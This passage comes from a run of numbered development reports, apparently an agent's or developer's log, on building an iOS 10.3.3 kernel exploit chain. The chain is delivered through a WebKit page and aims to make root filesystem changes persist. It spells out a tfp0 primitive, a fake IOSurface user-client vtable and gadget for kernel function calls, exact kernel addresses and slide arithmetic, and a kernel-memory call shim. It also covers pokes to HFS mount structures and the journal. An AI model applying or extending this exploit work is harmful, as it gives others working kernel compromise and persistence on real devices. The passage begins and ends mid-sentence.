  header located correctly (the current scan does not find it; `hfs_vcb` is
  not within the first 0x2000 bytes of the hfsmount - find its real offset from
  the HFS sources or by scanning for the `HFSJ`/`H+` signature while walking
  the struct), then `fsync` and reboot-test.
- Keep the proven call primitive (`run_go`: single groom attempt per fresh
  document, matched `v0map`/dylib, image 0x24000) - it landed on the first try
  twice in a row once the page and asset stamps matched.

## 138. The entry works; durability still blocked (end of session state)

Latest device runs, in order:

    root-done
    run enforce=0x1 mflag=0x1480d008 procyon=0 loader=0 mark=-1 ->
    up1: mount(null) r=-1 errno=14        <- mount(2) EFAULTs
    up1: mount r=-1 errno=14              <- same with the inline-fspec struct
    hfs: no attribute word found          <- no u32 with 0x2000 in hfsmp+0x08..0x200
    hfs: flags 0xa18035 -> 0xa18034       <- HFS_READ_ONLY cleared
    mnt_flag 0x1480d008 -> rw
    phase1 rc=0 errs=0 fsync=0 stage3=0 loader->/usr/sbin/racoon

So: the entry runs every time now, finds the hfsmount (`mp+0x8b4`, validated by
`hfs_mp == mp`), clears `MNT_RDONLY`, `MNTK_TYPENAME_OVERRIDE`,
`MNTK_WANTRDWR` and `HFS_READ_ONLY`, extracts the file set and reboots - and the
next load still reports `procyon=0 mark=-1`.

Two facts still missing:

1. **Where `vcbAtrb` really is.** My computed offset (`hfsmount+0xb8`) reads
   `0x27`, which is not an HFS+ attribute word, and a value scan of
   `hfsmp+0x08..0x200` for a word with `kHFSVolumeJournaled (0x2000)` finds
   nothing.  Either the rootfs is not journaled (`0x2000` absent) or the field
   is further out.  Next: widen the scan to 0x1000, log-only, and look for
   `0x100`/`0x2100`/`0x8100`; if there is no `0x2000` anywhere, the volume is
   not journaled and the durability gate is something else.
2. **Why `mount(2)` returns EFAULT.** It succeeded once with identical code, so
   the call is not structurally impossible from this process.  Next: from the
   entry, log `statfs("/")` and `access("/", R_OK)` before mounting, and retry
   `mount` after creating a vnode by path (e.g. `stat("/")`), to see whether the
   EFAULT depends on the exploit's process state rather than the arguments.

## 139. hfsmount dump: vcbAtrb is at +0xb4 = 0x80002000, but the write does not stick

The struct dump taken on device (read-only) maps cleanly onto `struct hfsmount`
from hfs.h:

    +0x00 hfs_flags        0xa18035
    +0x04 hfs_logical_block_size 0x1000
    +0x08 hfs_logical_block_count 0xa5459  (676953 blocks)
    +0x30 hfs_mp           == struct mount
    +0x6c hfs_uid / +0x70 hfs_gid  0x63 (99)
    +0x74 hfs_dir_mask/file_mask 0x01ed, 0x01ed
    +0xb0 signature area   0x0001482b  (H+ byte-swapped)
    +0xb4 attributes       0x80002000  = kHFSVolumeJournaled (0x2000) |
                                        kHFSVolumeSoftwareLock (0x8000)
    +0xf8 volume name      "Greensburg14G60…"

So the volume **is** journaled (my earlier 0..0x200 scan for 0x2000 missed it
because the word sits at 0xb4 inside a range I excluded) and it carries the
**software-lock** bit, which is exactly what would make HFS refuse writes while
`mount()`-level flags say rw.

Problem: writing `(0x80002000 & ~(0x8000|0x100|0x1)) = 0x2000` to hfsmp+0xb4
and reading it straight back returns `0x80002000` unchanged, while writing
hfsmp+0x00 (`hfs_flags`) in the same object *does* take (`0xa18035 ->
0xa18034`).  Two fields, same page, one write sticks and the other does not -
so either +0xb4 is not the live attribute word (a copy is used elsewhere, e.g.
the in-memory `hfs_vcb` vs the struct field) or the write is being reverted by
HFS between the write and the read.

Next session starts here: dump around +0xb0..+0xc0 *before and after* the write
in the same run (the dump already exists), and try the neighbouring words
(0xb0/0xb8) with the same before/after.  Also check whether HFS keeps the
authoritative attributes in `hfs_vcb` (the HFS+ volume header struct) rather
than in the scalar field the header names `vcbAtrb`; the "Greensburg…" string at
+0xf8 suggests an embedded on-disk VH copy further down the struct.

## 140. All in-memory gates cleared, writes still not durable - the device vnode

The diagnostic settled the offset question and the write path:

    diag PRE  b0=0001482b b4=80002000 b8=00000027 bc=d58f1da6
    diag W    b4->00002000  b8->deadbeef  b4again=00002000
    hfs: atrb@0xb4 -> 0x00002000
    phase1 rc=0 errs=0 fsync=0 stage3=0 loader->/usr/sbin/racoon

So `vcbAtrb` is genuinely at `hfsmount+0xb4`, the store sticks, and on that run
every gate we know of was off at once:

    MNT_RDONLY, MNTK_TYPENAME_OVERRIDE, MNTK_WANTRDWR,
    HFS_READ_ONLY, HFS_RDONLY_DOWNGRADE,
    vcbAtrb & (kHFSVolumeSoftwareLock|kHFSVolumeUnmounted|kHFSVolumeHardwareLock)

and the next boot still reports `run … procyon=0 mark=-1`.

Conclusion: the writes are being accepted by the VFS and are not reaching the
volume, and no in-memory flag changes that.  The remaining explanation is the
one the second analysis flagged early: at boot the root device vnode
(`hfsmp->hfs_devvp`) is opened **FREAD only**, and only `mount_common`'s update
path reopens it `FREAD|FWRITE` (vfs_syscalls.c:846).  In-memory flag pokes
cannot reopen a device vnode.

Therefore the whole problem reduces to **making `mount("hfs","/",MNT_UPDATE,…)`
work from this process**.  Today it returns EFAULT for every argument shape
tried (NULL, kernel 0x28 struct, inline-fspec struct, stack strings), yet it
returned 0 once with identical code, so it is not structurally forbidden.

Next session is a single investigation with a clear target:

1. log `errno` from `access("/", R_OK)`, `statfs("/")`, and `open("/", O_RDONLY)`
   immediately before the mount, to see whether path resolution works at all in
   this process (a bogus root/cwd would make `namei` return EFAULT);
2. try the mount from a `fork()`ed child (clean fd table, same uid/creds);
3. if `namei` is the problem, pass a path to a *known* vnode, e.g. `"/usr"`, or
   obtain one via `realpath("/")` first;
4. if mount remains impossible, the fallback is a kernel-text patch: patch the
   `FREAD` check in `bdevopen`/`hfs_mountfs` (we have physmap + text writes, and
   the exact syscall disassembly of mount(2) from the 8 MB dump).

## 141. mount(MNT_UPDATE) now succeeds - and the extraction after it panics

The decisive fix, read out of the kernel source: only clear MNT_ROOTFS and
MNTK_TYPENAME_OVERRIDE, and **leave MNT_RDONLY set**.  `mount_common` upgrades
only when the mount is still read-only:

    } else if ((mp->mnt_flag & MNT_RDONLY) &&
               (mp->mnt_kern_flag & MNTK_WANTRDWR) && (device_vnode = mp->mnt_devvp)) {
        ... bdevsw[maj].d_open(dev, FREAD | FWRITE, S_IFBLK, p);
    }

Clearing MNT_RDONLY ourselves (all earlier attempts) skipped that branch, which
is why mount returned 0 and did nothing.  With the flag left set and the
argument layout taken from HFS's `vfstable` (`VFC_VFSLOCALARGS` is set, so
`data` is `{ char *devpath; <fs args> }` - verified from the 8 MB dump:
`vfsflags = 0x161b2`), the call succeeds and mount_common clears MNT_RDONLY:

    up1: A(devptr+args) r=0 errno=0
    up1: mount r=0 errno=0 mf=0x04809008 mk=0x80590000

The extractor was also lying about errors: `write_all()` failures were not
counted and file sizes were never checked.  Both are now accounted for and the
file set does land (`phase1 rc=0 errs=0`, no write/short errors).

Immediately after that, the latest run panicked during the extraction:

    kernel abort type 4 fault_type=0x1 fault_addr=0xccb54000 r2=0x00000dfe

i.e. a ~3.5 KB write into a bad address while writing files onto the
freshly-upgraded volume - most likely a stale buffer-cache/journal interaction
from remounting a live, dirty rootfs and writing 6.5 MB immediately after.

Next session, in this order:

1. After the successful mount, write ONE small file, `sync`, reboot (no bulk
   extraction).  That isolates durability from the panic and answers "do writes
   survive" cheaply.
2. If the single file survives: extract in small batches with a `sync` between
   them, or write to a staging directory under /var and copy in.
3. If it panics even for one file, the remount itself is unsafe on a live
   rootfs; the alternative is the kernel-text route (patch the FREAD check in
   bdevopen so the boot-time device vnode is writable without a remount).

## 142. Definitive: even one 8-byte file does not survive, and the raw VH write is EBUSY

Isolation test (no bulk extraction, one file):

    run … procyon=0 loader=0 mark=-1 ->        (state at start)
    up1: A(devptr+args) r=0 errno=0             (real mount_common upgrade)
    phase1 rc=0 errs=0 stage3=0 loader->        (nothing extracted: ONE_FILE)
    vh: open O_RDWR failed errno=16             (EBUSY: HFS owns the device)
    … next boot: run … mark=-1                  (the 8-byte file is gone)

So: mount_common really does take the upgrade branch and clear MNT_RDONLY, the
8-byte write is accepted, sync runs - and the file is still absent after reboot.
Marking the volume dirty on disk by hand is impossible while HFS holds the
device (EBUSY).  HFS never flushes a dirty VH for this mount, so the journal -
which does contain our transactions - is not replayed at boot.

The two remaining levers are both kernel-level:

1. **Make the boot mount writable from the start**: patch the `FREAD` argument
   in `bdevopen`/`hfs_mountfs` (or the `ronly` computation in mount_common) via
   the physical map, so the root device vnode is opened FREAD|FWRITE during
   boot and the volume is never in the "mounted read-only" state at all.  This
   is procyon's approach in spirit and needs no mount(2), no journal games and
   no flag pokes.
2. Force HFS to write its volume header: patch (or call) the flush path so the
   on-disk `vcbAtrb` loses kHFSVolumeUnmountedMask; then the next boot replays
   the journal and the files appear.

(1) is the cleaner one and uses machinery already proven on this device
(physmap + kernel text writes + `kvtophys`).

## 143. hfs_sync disassembled: the read-only early-out, and why a patch is risky

`vfs_sync` for HFS was found through the vfstable (`kbase+0x3e9c6c` ->
`vfc_vfsops` -> ops[6]) and its first 2 KB dumped with `tfp0`
(`/var/mobile/Media/sync.bin`).  Entry:

    push {r4,r5,r6,r7,lr} ... mov r6,r0 ; r4 = VFSTOHFS(mp)
    0038  ldr  r0,[r4]            ; hfs_flags
    003a  tst  r0,#0x40000
    003e  bne  0x46               ; -> early out (unlock, return 0)
    0040  ldr  r1,[r4,#0x484]
    0044  cbz  r1,0x6e
    0046  ... unlock, return 0
    006e  tst  r0,#1              ; HFS_READ_ONLY
    0072  bne  0x280              ; -> skip the whole sync
    ...

So `hfs_sync` returns without doing anything when `hfs_flags & HFS_READ_ONLY`
is set - exactly the flag we clear, so this is *not* why our sync is a no-op.
Deeper in the function the journal/transaction work begins (transaction lists at
+0x430/+0x438, journal object at +0x43c, calls into the journal and
`buf_meta_bread`-style helpers), and the volume-header flush is one of those
calls.

Patching this blind is not sensible: the function interleaves journal
checkpointing, transaction commit and VH flush, and a wrong patch here can
corrupt the volume (the one outcome that costs a restore).  The remaining work
is to identify the VH-flush call precisely (it is one of the negative `bl`
targets around 0x14a-0x160) and decide between:

1. calling it directly with a minimal stub (needs a kernel-call primitive we do
   not have yet);
2. patching the condition that skips it;
3. or going back to the device-open route and patching `bdevopen`'s FREAD, which
   affects the next boot only if the patch can be made persistent - it cannot,
   so this route requires the VH dirty bit on disk, which is EBUSY to us.

State at the end of this session: mount succeeds, writes are accepted and
verified, nothing survives a reboot, and the remaining fix is a kernel patch
inside HFS's sync/flush path that needs the HFS 3789 sources to do safely.

## 144. Why nothing persisted: the dirty byte was never set, and the kernel's
##      own write-upgrade cannot write the volume header

Verified against the decompressed 10.3.3 kernelcache (armv7, static base
0x80001000) and Apple's hfs-366.70.1 sources:

    hfsmount + 0x0B2   hfs_header_dirty        (bool)
    hfsmount + 0x0B3   hfs_header_minor_change (bool)
    hfsmount + 0x0B4   vcbAtrb
    hfsmount + 0x3BC   jnl
    hfsmount + 0x480   hfs_syncers
    hfsmount + 0x484   hfs_freeze_state
    hfs_sync           0x8117DC48 (+1 = Thumb)
    hfs_flushvolumeheader 0x811801C4 (+1)
    hfs_flush          0x8118F7CC (+1)

`IsVCBDirty(vcb)` is `hfs_header_minor_change || hfs_header_dirty` - NOT
`vcbAtrb` (hfs.h:475).  `hfs_sync(mp, MNT_WAIT, ctx)` flushes the VH only when
that is true:

    8117ec1a  ldrb.w r0,[r5,#0xb3]      ; minor
    8117ec20  ldrb.w r0,[r5,#0xb2]      ; dirty
    8117ec28  cmp    r1,#1              ; waitfor == MNT_WAIT
    8117ec30  bl     #0x811801c4        ; hfs_flushvolumeheader(hfsmp, 1)
    8117ec3e  ldr.w  r0,[r5,#0x3bc]     ; if (hfsmp->jnl) hfs_flush(...)

And `hfs_flushvolumeheader` starts by bailing out when HFS_READ_ONLY is set
(hfs_vfsops.c:3731, `if (hfsmp->hfs_flags & HFS_READ_ONLY) return 0;`).

Crucially, the kernel's own write-upgrade path (hfs_mountfs) does:

    hfsmp->vcbAtrb &= ~kHFSVolumeUnmountedMask;      /* mark volume dirty */
    retval = hfs_flushvolumeheader(hfsmp, HFS_FVH_WAIT);   /* <-- returns 0
        silently, because HFS_READ_ONLY is still set here */
    ...
    hfsmp->hfs_flags &= ~HFS_READ_ONLY;              /* only now */

so the on-disk VH keeps its "cleanly unmounted" bit after our remount, and the
journal is never replayed.  This, not the remount itself, is the whole failure.

Why our own dirty poke never happened: in the `tessera_run` diag block the
hfsmount was validated with `*(hfsmp + 0x30) == mp`, that check failed, and the
whole `if (hfsmp2)` block - including the +0xB2 poke - was skipped.  The logs
show only the fallback line (`hfs: HFS_READ_ONLY cleared -> 0xa18034`), never
`diag PRE` / `hfs: atrb@...`.  So `sync()` ran with IsVCBDirty false and did
nothing, exactly as observed.

Minimal fix to test (no kexec needed):

1. hfsmp = *(rootmnt + 0x8b4)  (== _vfs_fsprivate, verified)
   validate by +0x4 hfs_logical_block_size in {512,1024,2048,4096} and
   +0x8 hfs_logical_block_count > 1000 - do NOT use +0x30.
2. clear bit 0 of *(hfsmp) only if set (HFS_READ_ONLY).
3. write marker file, fsync it.
4. set *(u8*)(hfsmp + 0xB2) = 1  (read-modify-write the word at 0xB0 with
   0x00010000 - the old mask 0x00010100 also clobbered +0xB1).
5. sync();  log flags, dirty read-back, vcbAtrb.
6. reboot; the marker should survive, because the VH is dirty on disk and the
   journal now gets replayed.

## 145. Implemented: verified dirty-byte write + fsync'd marker

`tessera_run` now, after the proven `mount(MNT_UPDATE)` upgrade:

    hfsmp = *(rootmnt + 0x8b4)                  /* _vfs_fsprivate */
    validate: *(hfsmp+4) in {512,1024,2048,4096} and *(hfsmp+8) > 1000
    clear HFS_READ_ONLY (bit 0 of *(hfsmp)) if set
    *(u32*)(hfsmp+0xB0) |= 0x00010000           /* hfs_header_dirty @ +0xB2 */
    marker written explicitly + fsync + close
    sync()
    read back flags, dirty/minor, vcbAtrb and the raw VH at byte 1024

The old diag block's `*(hfsmp+0x30)==mp` validation is no longer in the path
(it rejected the real hfsmount, so the dirty byte was never written); its
0x00010100 mask also clobbered +0xB1 and is replaced by 0x00010000.

Log lines to read on the next run:

    dirty PRE hfsmp=… bs=… bc=… flags=… atrb=… jnl=…
    dirty SET b0 … -> … dirty=1 minor=0 disk_atrb=…
    dirty POST flags=… dirty=0 minor=0 atrb=… (was …) disk_atrb old -> new
    (next boot) run … mark=0        <- marker survived

## 146. kexec primitive implemented (offline-verified layout)

sockH3lix kutil.m ported onto the sock_port tfp0 flow, armv7:

    real IOSurfaceRootUserClient  -> find_port(uc, task_self_addr())
    port_kaddr + 0x48             -> ip_kobject (kport_t, 10.x 32-bit)
    obj                           -> vtable
    vtable[0xE1]                  -> guard: target must start with
                                     0x47702000 (movs r0,#0; bx lr)
    fake vtable (0x1000 copy)     -> slot 0xE1 = kbase+0x2D0D45
                                     (0x802D1D45: ldr r0,[r0,#0xc]; bx lr)
    fake client (0x5c copy)       -> +0x04 refcount 100
                                     +0x0C = fake+0x100   (trap pointer)
                                     +0x5C __ipc 100
    ip_kobject = fake client
    trap at fake+0x100            -> {x0, func|1, 0}
    IOConnectTrap6(uc, 0, x1..x6)

Calls used after the mount upgrade (addresses are static; add the slide and
set bit 0, all Thumb):

    vfs_context_current   0x8011307E
    hfs_sync              0x8117DC48   (mp, MNT_WAIT=1, ctx)
    hfs_flush             0x8118F7CC   HFS_FLUSH_FULL=2
                                       HFS_FLUSH_JOURNAL_META=1 (waits for IO)
                                       HFS_FLUSH_CACHE=3 (DKIOCSYNCHRONIZE)

hfs_flush source (hfs_vfsutils.c:3610): HFS_FLUSH_JOURNAL does NOT set
JOURNAL_WAIT_FOR_IO and does no cache flush, so the userland sync() alone can
lose the journal write across an immediate reboot.  The kexec sequence forces
FULL, waits (JOURNAL_META), then issues the device cache barrier (CACHE).

A raw volume-header probe (`vh pre/post: r/errno/sig/atrb`) around the calls
makes the on-disk state visible before the reboot.  If the slot guard fails the
whole kexec path is skipped and nothing is patched.

The fake vtable/client mappings are leaked on purpose: mach_vm_deallocate on a
memory-object mapping asserts in VM (report 118/119).

## 147. Reboot already syncs; so the failure is the journal, not a lost write

xnu-3789.70.16 bsd/kern/kern_shutdown.c:149 reboot_kernel(howto): with howto=0
(no RB_NOSYNC, no RB_QUICK) it runs proc_shutdown(), sync(NULL),
vfs_unmountall(), then waits up to 100 rounds for count_busy_buffers() to reach
zero.  So `reboot(0)` is not the thing discarding our writes; a full sync and
unmount were already happening in every earlier attempt.

Consequences:

- `dirty 1->0` proves only that the in-memory VH was assembled:
  MarkVCBClean runs before journal_modify_block_end()/hfs_end_transaction(),
  and neither return is checked (hfs_vfsops.c ~4044-4181).
- `hfs_sync`'s trailing `hfs_flush(HFS_FLUSH_JOURNAL)` return is ignored, and
  HFS_FLUSH_JOURNAL sets neither JOURNAL_WAIT_FOR_IO nor a cache barrier.
- `hfs_flush(HFS_FLUSH_FULL)` also hides the cache-flush error: journal_flush
  records it and returns literal 0 (hfs_journal.c ~4604-4683).  So FULL is
  weak diagnostically; JOURNAL_META (waits for I/O) followed by CACHE
  (DKIOCSYNCHRONIZE, errno returned) is the honest pair.

Therefore the current run calls, via kexec, and logs each result:

    ctx = vfs_context_current()
    r1  = hfs_sync(mp, MNT_WAIT, ctx)
    r2  = hfs_flush(hfsmp, HFS_FLUSH_FULL)          (unmount-equivalent)
    r3  = hfs_flush(hfsmp, HFS_FLUSH_JOURNAL_META)  (waits for journal/metadata IO)
    r4  = hfs_flush(hfsmp, HFS_FLUSH_CACHE)         (device cache barrier, errno)

plus a raw VH probe before/after (r, errno, bytes at 0 and 1024) so the bite
of the volume header can be inspected without rebooting.

If this still loses the marker while r1..r4 are all 0, the remaining suspects
are replay-side, per hfs_journal.c: durable journal `end` checkpoint never
written, JOURNAL_RESET, kJIJournalNeedInitMask, journal invalid, or
lastMountedVersion != kHFSJMountVersion.

## 148. The 19:35 panic explained: the old poke corrupted vcbSigWord

hfs-366.70.1 hfs.h declares, in this order:

    u_int16_t vcbSigWord;              /* 0xB0 */
    bool      hfs_header_dirty;        /* 0xB2 */
    bool      hfs_header_minor_change; /* 0xB3 */
    u_int32_t vcbAtrb;                 /* 0xB4 */

The removed legacy block did `word@0xB0 |= 0x00010100`, i.e. it set bit 8 of
vcbSigWord (0x482B 'H+' -> 0x492B) as well as +0xB2.  The run's own log shows
it: `dirty SET b0 0x0000492b` - the signature was already 0x492B before the
dirty byte was ever set.  `sync()` then entered hfs_flushvolumeheader with a
bogus signature, took the wrong path and panicked (phone rebooted by itself).

That also explains why only this one run panicked: it is the first boot in
which the legacy block's `*(hfsmp+0x30)==mp` validation happened to succeed,
so the corrupting write actually executed.

Fixes now in the payload:

- the whole legacy block is deleted (blind vcbAtrb scan, 0xdeadbeef probe,
  0x00010100 mask);
- the dirty write is `word@0xB0 |= 0x00010000` only, preserving vcbSigWord;
- before touching the header the signature is checked and the run refuses to
  flush anything unless vcbSigWord is 0x482B (HFS+) or 0x4244 (HFS);
- run markers `phase1-marker`, `pre-sync`, `post-sync` bracket the step that
  panicked.

Earlier boots that did not run the legacy block did `dirty 1 -> 0` through
`sync()` without panicking, so the remaining path is proven; the panic was a
direct consequence of the corrupted signature word.

## 149. Correction: the sig-corruption theory was wrong; the panic is in sync()

Run at 20:00 (?n=9) panicked twice, both times with a *valid* signature:

    dirty PRE … atrb=0x80002000 flags=0x00a18034 jnl=0xc3050f00
    dirty SET b0 0x0101482b -> 0x0101482b dirty=1 minor=1
    phase1-marker
    pre-sync              <- then the phone rebooted

0x0101482b is vcbSigWord=0x482B with dirty=1 and minor=1 already set by the
kernel.  Compare the two boots that survived sync() (19:21, 19:24):
`b0=0x0000492b` (sig 0x492B, i.e. *corrupt*) with dirty=0, minor=0, and
atrb=0x00002000.  So the signature was not what panicked - the surviving runs
had it corrupted.

What actually differs:

    survived sync():  atrb=0x00002000 (software lock 0x8000 cleared), minor=0
    panicked in sync(): atrb=0x80002000 (lock set), minor=1

and sync() starts with `vnode_iterate(mp, 0, hfs_sync_callback, &args)` before
it ever reaches hfs_flushvolumeheader, which fits a panic that leaves no later
log line.

Changes for the next run:

- clear kHFSVolumeSoftwareLockMask (0x8000) in vcbAtrb before the flush (the
  surviving boots had it cleared; the old block did it by accident);
- do NOT call userland sync(); call hfs_flushvolumeheader(hfsmp,
  HFS_FVH_WAIT), hfs_flush(JOURNAL_META), hfs_flush(CACHE) directly via kexec,
  which skips vnode_iterate entirely;
- journal object read before/after each call (report 148) so commit state is
  visible without rebooting.

If this panics too, the panic is in HFS's flush path itself rather than
vnode_iterate, and the direct-buffer route (buf_meta_bread/buf_bwrite on the
volume-header block) becomes the next approach.

## 150. The kexec panics were our address arithmetic (slide + offset instead of slide + static VA)

Panic logs pulled with `idevicecrashreport` (they live in the CrashReporter
container, not in Media):

    panic(cpu 1): sleh_abort: prefetch abort in kernel mode:
    fault_addr=0x118d0d44        (WebContent pid 195)
    fault_addr=0x19ad0d44        (pid 190)
    fault_addr=0x76d0d44         (pid 193)

At 21:12 kbase was 0x91601000, so slide = 0x11600000 and
0x11600000 + 0x2D0D45 = 0x118D0D45 — exactly the fault address (minus the
Thumb bit).  We had written `slide + 0x2D0D45` into vtable[0xE1] and passed
`slide + 0x117CC49` etc. as call addresses, i.e. we dropped the 0x80000000
base of every static VA.  The trap therefore jumped to unmapped memory and the
kernel prefetch-aborted on the first kexec call.

Correct convention (same as kva_of): runtime = (kbase - 0x80001000) + static_VA.

    gadget              0x802D1D45
    vfs_context_current 0x8011307E | 1 = 0x8011307F
    hfs_sync            0x8117DC48 | 1 = 0x8117DC49
    hfs_flushvolumeheader 0x811801C4 | 1 = 0x811801C5
    hfs_flush           0x8118F7CC | 1 = 0x8118F7CD

The chain and sock_port are not at fault: with enough wall-clock time the
exploit lands (2/2 in the 20:53 capture, one run reached
`READING VIA FAKE PORT WORKED` / `Kernel base: 0x91601000`).  The apparent
"chain flake" was partly the leak loop taking longer than the reload interval.

Also: /var/mobile/Media/tessera.log is root-owned and no longer writable by the
payload, so every log line is mirrored to syslog ("TESS ...") and to
tl2.log/tl3.log, and panic logs are read with idevicecrashreport.

## 151. kexec works; the second panic was mp vs hfsmp

Panic at 21:54 (slide 0x16c00000, text base 0x96c01000):

    pc: 0x96cdb0d8  lr: 0x97d7dc81  r9: 0x97d7dc49  r10: 0x00000001
    r0: 0x00000478  far: 0x0000047f

r9 = kbase + 0x117CC49 = hfs_sync, r10 = 1 = MNT_WAIT, lr = hfs_sync+0x38
(the hfs_lock_mount call).  r0 = 0x478 = hfsmp + 0x478 with hfsmp == 0.

We passed hfsmount as hfs_sync's first argument, but hfs_sync takes the
mount and does hfsmp = *(mp + 0x8B4).  Dereferencing hfsmount+0x8B4 gave 0,
so it tried to lock 0x478.

Fix: pass `mp` (rootmnt) to hfs_sync.  flushvolumeheader/hfs_flush keep taking
hfsmp.

This panic also proves the trap primitive itself works: the fake vtable slot
reached the gadget, the member call dispatched, and hfs_sync was executing with
the arguments we set.

## 152. The last layer, measured: the journal's first write fails and HFS
##      invalidates it, so every later transaction is EINVAL

Run at 21:58 (?n=14), kexec trap confirmed working (slot probe 0x47702000,
ctx valid).  Measured journal state around the flush calls:

    before:  J=0x805fe200  fl=0x00200000 (only JOURNAL_USE_UNMAP)
             ab=0 aio=0 err=0 cur_tr=0x81c94268 act=0 nested=0
             H=0x8067d000 magic=0x4A4E4C78 start=0x6E000 end=0x6E000
             size=0x800000 seq=0xCC2169
    after hfs_sync(mount, MNT_WAIT, ctx):
             fl=0x00220000 (JOURNAL_INVALID set) ab=1
             cur_tr=0x81c95d90, start/end unchanged
             hfs_sync returned 22; hfs_flushvolumeheader returned 22 (its
             hfs_start_transaction sees JOURNAL_INVALID and maps it to EINVAL);
             hfs_flush(META) -1; hfs_flush(CACHE) 0.

So the very first journal write fails, finish_end_transaction takes its
bad_journal path (-1, sets flush_aborted and JOURNAL_INVALID), and everything
afterwards fails with EINVAL.  start==end means nothing is replayable at boot,
which is why no file ever survived.

Also disproved two theories of mine: vcbAtrb 0x80002000 is
kHFSUnusedNodeFixMask + journaled (NOT a software lock; 0x8000 is bit 13, not
bit 31), and the 19:21/19:24 syncs that "worked" had a corrupted signature and
still cleared dirty - the correlation was coincidence.

Symbols available in the kernelcache for the next test:
    _buf_meta_bread  _buf_bwrite  _buf_brelse  _buf_dataptr  _buf_getblk
    _vnode_open
so the device's writability can be tested from the kernel: read the block that
contains the volume header, write it back unchanged with buf_bwrite, and check
the return.  A zero return proves VNOP_STRATEGY writes reach the device and the
failure is journal logic; an error proves the device vnode is still read-only
and the mount upgrade never reopened it for write.

## 153. Direct journal commit instead of hfs_sync (and RB_NOSYNC to keep it)

Found from hfs_flush's code (0x8118F7CC), not from symbols:

    journal_flush       0x81167368 (+1 thumb)
    hfs_lock_global     0x8118EC40 (+1)
    hfs_unlock_global   0x8118EB58 (+1)

hfs_flush does exactly: hfs_lock_global(hfsmp, 1); if (hfsmp->jnl)
journal_flush(hfsmp->jnl, options); hfs_unlock_global(hfsmp).

New run sequence (tessera_run):

  1. unlink + O_CREAT|O_EXCL /usr/.tessera-persist, write 8 bytes, fsync
     (a fresh name guarantees a new catalog-entry transaction; the old
     transactions were aborted by the journal failure)
  2. J = *(hfsmp+0x3BC); log flags/ab/cur_tr/start/end
  3. kexec hfs_lock_global(hfsmp, 1)
  4. kexec journal_flush(J, 3)   (JOURNAL_WAIT_FOR_IO|JOURNAL_FLUSH_FULL)
  5. kexec hfs_unlock_global(hfsmp)
  6. log the journal again
  7. reboot(4)  -- RB_NOSYNC

Why reboot(4): a normal reboot(0) runs sync() + vfs_unmountall(), which
re-enters the HFS path that fails and would poison the journal right after a
successful flush.  RB_NOSYNC leaves the committed journal as the only
persistent record, which is what boot replay consumes.

Notes from review: journal_flush returns 0 on its normal exit even if the
internal end_transaction/ioctl failed, so the journal flags (INVALID,
flush_aborted), cur_tr and start/end afterwards are the real result.  A
nonempty cur_tr matters (an empty reusable transaction has nothing to
commit).  The clean-unmount bit is not required for replay; journal_open
replays when the on-disk header has start != end.

## 154. Page regression: scw[228] must stay poolStart

The full-install page edit changed

    scw[228]=poolStart>>>0;                  (worked: 19:47 reached the entry)
to
    scw[228]=((poolStart + 0x1000000 - 0x20000)>>>0);

After that change every attempt reached BUILT/HOT and never entered the loader:
no loader T/X/F syslog, no "phase entry: begin", no log write - the process just
died.  Reverted to poolStart for ?n=26.  This is the trampoline destination; a
16 MB displacement puts it outside the mapped JIT pool.

Also noted: idevicesyslog only shows WebKit messages while a page actually runs,
and it dies across reboots.  Since tf_mlog can only create files as root
(/var/mobile/Media is root-owned, the mobile fallbacks cannot be created under
the sandbox), a pre-root death leaves no record unless the capture is restarted
after the reboot and kept alive during the attempt.

State entering the next session:
- payload builds; staged files exist and verify from /var/mobile/Media;
- root gate is split into root-tfp0 / root-mount / root-credentials;
- the last confirmed payload execution (20:45) aborted at the old combined
  phase=root, so the new gate has not yet been exercised;
- landing remains the limiting factor (~1 in 3).

## 155. The journal failure is end_transaction's blockmap; page generator
##      still had the 154 regression; stack-args shim + pre-canary probes

### The page generator would have wasted the next landing

`mkpage.py` still emitted `scw[228]=((poolStart + 0x1000000 - 0x20000)>>>0)`
(report 154's regression): the revert was made only in the served page, so
every rebuild of the documented command reproduced it.  Fixed to
`poolStart>>>0`; the served `run_go.html` is rebuilt and re-stamped
(`v0map.js?v=` / `v0rtex.dylib?v=` now carry the new dylib mtime).

### Why the first journal write fails (kernelcache disassembly, offline)

The three kernel strings behind the bad-journal path, found by disassembling
the journal subsystem (`journal_flush` 0x81167368, its helper cluster, and
the function that sets `flush_aborted` + `JOURNAL_INVALID` at
`J+0x40`/`J+0x38|=0x20000` — exactly the state measured in 152):

    jnl: %s: end_tr: vnop_blktooff failed
    jnl: %s: end_tr: can't blockmap the buffer
    jnl: %s: end_tr: blk not physically contiguous on disk

So `end_transaction` dies while mapping a transaction buffer through the
journal file's own VNOPs (blktooff → blockmap → contiguity) before anything
reaches the device.  Every persistence path routes through this: hfs_sync's
transactions, `journal_flush`, and `hfs_flushvolumeheader` (which first calls
`hfs_start_transaction`, hence its EINVAL once the journal is INVALID, and
then reads the VH block through the buffer cache, not through a private
device write).  Consequence: no flag poke in the mount can fix persistence
while the journal file's blockmap fails; either that blockmap is made to
work or the journal route is structurally dead.

Also decoded, `hfs_flush(hfsmp, options)` at 0x8118F7CC: options 0..5 (else
EINVAL), does lock_global → journal_flush(jnl, opts) → unlock_global, and for
option 5 additionally flushes the device's dirty buffers
(`buf_flushdirtyblks` on `hfs_devvp` at `hfsmp+0x34`) — the
unmount-equivalent durability step, stronger than anything the current
tf_commit did after the journal flush.

### Changes (all built and deployed to bootstrap/run)

1. mkpage.py scw[228] (above).
2. `tf_ensure_writer` is advisory: a failed device-open probe or a failed
   fallback open now logs and continues instead of aborting (its offsets were
   never exercised; aborting on them would waste a landing at writer-open).
   The canary remains the only gate for heavy work.
3. Stack-args kernel-call shim (`shim_init`/`shim_call`): a 56-byte Thumb
   stub written into a `kmem_alloc` page that assembles a full AAPCS call
   (r0-r3 + 4 stack words + fn) from a table, because the IOSurface trap
   passes r0-r6 only and `buf_meta_bread(vp, blkno64, size, ctx, bpp)` needs
   two stack words (ABI confirmed from its own disassembly:
   `_buf_meta_bread` 0x800ed65e, ctx@sp+0, bpp@sp+4).  Self-tested against
   the trap-called `vfs_context_current` (0x8011307e); failure only skips the
   probes.  If kernel heap turns out to be XN on this SoC, the prefetch
   abort panics before any transaction - a tolerable reboot.
4. Pre-canary probe (`tf_probe_journal`/`tf_probe_block`): reads the journal
   header block (blk 0, 1024) through `jnl->vnode` (J+0x18 or J+0x28,
   whichever has `v_mount(+0x84) == mp`) with `_buf_meta_bread`, logs the
   returned bytes (magic 0x4a4e4c78, start/end), releases the buffer with
